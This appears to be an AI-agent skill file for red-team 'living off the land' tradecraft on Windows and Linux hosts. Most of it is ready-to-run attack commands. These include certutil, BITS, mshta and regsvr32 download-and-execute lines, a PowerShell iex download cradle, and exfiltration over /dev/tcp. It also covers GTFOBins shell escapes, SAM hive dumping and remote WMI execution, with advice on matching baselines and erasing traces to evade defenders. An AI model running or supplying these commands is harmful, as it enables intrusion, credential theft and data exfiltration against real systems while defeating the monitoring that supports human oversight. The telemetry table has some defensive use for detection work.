---
name: s3x-living-off-the-land
description: Operate with only what the host already ships — LOLBAS/GTFOBins selection, signed-binary proxying, WMI and scheduled-task execution, native archiving and transfer, built-in downloaders, credential and recon commands, and the signature each still leaves. Use when uploads are blocked or an allowlist exists. Skip when you can drop a real tool.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [lolbas, gtfobins, living-off-the-land, wmi, signed-binary, opsec]
---

# 🧰 Living Off the Land

> No binaries, no hashes, no upload. Everything the defender installed becomes
> your toolkit — and their allowlist becomes your cover.

## When to use

- Egress is filtered, upload is blocked, or the host has an application allowlist.
- You must keep the artifact count near zero.

## Preconditions

- A shell without upload capability, or an application allowlist.
- The local 4688/exec baseline to match against (get it before choosing a binary).
- Confirmation that the chosen binary exists and is not blocked.
- A cleanup path for every cache (certutil, BITS, schtasks) you touch.

## Rule zero — is this actually a LOLBin here?

A LOLBin is only useful if it exists **and** is not blocked. Verify both:

```powershell
Get-Command certutil,mshta,rundll32,regsvr32,msbuild,installutil,wmic,dotnet,bitsadmin,curl,tar,makecab -ea 0 | select Name,Source
Get-ChildItem C:\Windows\Microsoft.NET\Framework64\v4.0.30319\ | ? Name -match 'csc|msbuild|installutil'
```

An allowlist that permits `certutil` but blocks outbound from it is a trap — test
with one small fetch before committing a plan.

## Windows — by job

| Job | Command | Signature left |
|-----|---------|----------------|
| Download | `certutil -urlcache -split -f http://h/x x` | 4688, `certutil` in the request log |
| Download (quiet) | `bitsadmin /transfer j /download /priority high http://h/x C:\p\x` | BITS event log 59/60 |
| Download | `curl.exe -o x http://h/x` (Win10+) | 4688, plain |
| Decode base64 | `certutil -decode x.b64 x.exe` | 4688, `-decode` |
| Execute .NET | `InstallUtil.exe /logfile= /LogToConsole=false /U x.dll` | 4688, `InstallUtil` |
| Execute .NET | `dotnet x.dll` | 4688, low signal |
| Execute scriptlet | `regsvr32 /s /n /u /i:http://h/x.sct scrobj.dll` | 4688 + network from `regsvr32` |
| Execute HTML | `mshta http://h/x.hta` | 4688 + network |
| Compile from source | `csc.exe /out:x.exe x.cs` | 4688, `csc` |
| Run a build | `msbuild.exe x.csproj` | 4688, project file on disk |
| Remote exec (WMI) | `wmic /node:$T process call create "cmd /c ..."` | WMI-Activity, `WmiPrvSE` child |
| Scheduled exec | `schtasks /create /tn X /tr "..." /sc once /st 00:00` | 4698 |
| Archive | `makecab x x.cab`, `tar -czf x.tgz dir` | 4688 |
| Copy locked file | `esentutl /y x /vss /d y` | 4688 |
| Export event log | `wevtutil epl Security C:\p\s.evtx` | 4688 |
| Dump registry hive | `reg save hklm\sam C:\p\sam` | file write |
| Shadow copy | `vssadmin create shadow /for=C:` | 4688, VSS events |
| Ads/ADS write | `type x > y:stream` | USN |
| Recon | `dsquery * -limit 0`, `nltest /dclist:`, `whoami /all`, `net view` | 4688 + LDAP/SAMR |

Long one-liners are the thing hunters grep for. Prefer three short commands over
one `cmd /c "a && b && c"` — each short one blends into the baseline.

## Windows — WMI as an execution bus

```powershell
# local and remote process creation without a service or file
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd /c calc'}
# remote
$o = Invoke-CimMethod -ComputerName $T -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd /c whoami > C:\p\o.txt'}
# query proof
Get-CimInstance Win32_Process -Filter "ProcessId=$($o.ProcessId)" | select CommandLine,ParentProcessId
```

WMI children appear under `WmiPrvSE.exe` — plausible on a server, obvious from
`explorer.exe`.

## Windows — PowerShell without `-enc`

```powershell
# download cradle, short form
$c=New-Object Net.WebClient;$c.DownloadString('http://h/x')|iex
# AMSI-safe variants belong to s3x-payload-engineering, not here
# base64 only when the string really needs it (it is a signature)
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('...'))|iex
```

`-EncodedCommand` is the most-detected flag in existence. Use it only when quoting
actually breaks the command.

## Linux — GTFOBins

```bash
# read/write/exec primitives from ordinary binaries (verify against gtfobins.github.io)
awk 'BEGIN{system("/bin/sh")}'
find . -exec /bin/sh -p \; -quit
vi -c ':!/bin/sh' /dev/null
less /etc/passwd      # then !sh
tar -cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh
python3 -c 'import os;os.system("/bin/sh")'
# file transfer with what exists
curl -sO http://h/x; wget -q http://h/x; base64 -d x.b64 > x
# exfil without curl
cat f > /dev/tcp/10.0.0.5/9001
```

`/dev/tcp` is the single most useful one-liner on a stripped host: no curl, no
wget, no python. On busybox, `nc` variants differ (`-e`, `-q`, `-w` support).

## Telemetry map — detection signature per family

| Family | What still fires |
|--------|------------------|
| `certutil` download | `certutil` URL + `-urlcache` in 4688; PI/EDR script heuristics |
| `regsvr32 /i:http` | `scrobj.dll` in the command line — heavily signatured |
| `mshta http` | `mshta` with an external URL |
| `wmic process call create` | WMI-Activity, `WmiPrvSE` parent, deprecated-binary rules |
| `schtasks /create` | 4698 with a short interval |
| `bitsadmin` | BITS job events, `bitsadmin` in 4688 |
| `csc`/`msbuild` | compiler in 4688 from a user-writable path |
| `/dev/tcp` | nothing in the app log; a socket from `bash` is the only trace |

Mitigation: match the *local baseline*. On a build server, `msbuild` and `csc` are
free. On a DC, they are suspicious. Read the baseline first
(`Get-WinEvent -FilterHashtable @{Id=4688} -MaxEvents 300`).

## Cleanup

```powershell
certutil -urlcache * delete          # cleans the certutil cache, one call
bitsadmin /list /allusers ; bitsadmin /cancel <guid>
schtasks /delete /tn X /f
Remove-Item C:\p\x.exe,C:\p\x.cab -Force
```
On Linux remove everything you wrote, including `/dev/shm` and any `~/.cache` entries
from package managers you invoked.

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| `certutil` fetch returns 0 bytes | proxy blocks it | try `curl.exe`, then BITS |
| `regsvr32` silently fails | 32-bit only / scrobj missing | use the 32-bit executable from `SysWOW64` |
| `mshta` hangs | modal dialog | add `/s`-style flags or use an `.hta` with `window.close()` |
| `wmic` deprecation error on Server 2022+ | WMIC feature removed | fall back to `Invoke-CimMethod` |
| BITS job stuck at `Transferred` | proxy auth prompt | `bitsadmin /setcredentials` or switch |

## Checklist

- [ ] Binary presence and allowlist behaviour verified per tool
- [ ] Command lengths short, arguments matching the local baseline
- [ ] WMI/cim preferred over service install for one-shot execution
- [ ] Transfer verified before depending on it
- [ ] Every artifact (and cache entry) added to the cleanup list
- [ ] `certutil -urlcache * delete` and BITS cancel included in teardown

## Handoff

→ `s3x-windows-stealth-tradecraft` or `s3x-linux-post-exploitation` (host work),
`s3x-covert-exfil` (data out), `s3x-report-deliverable`.
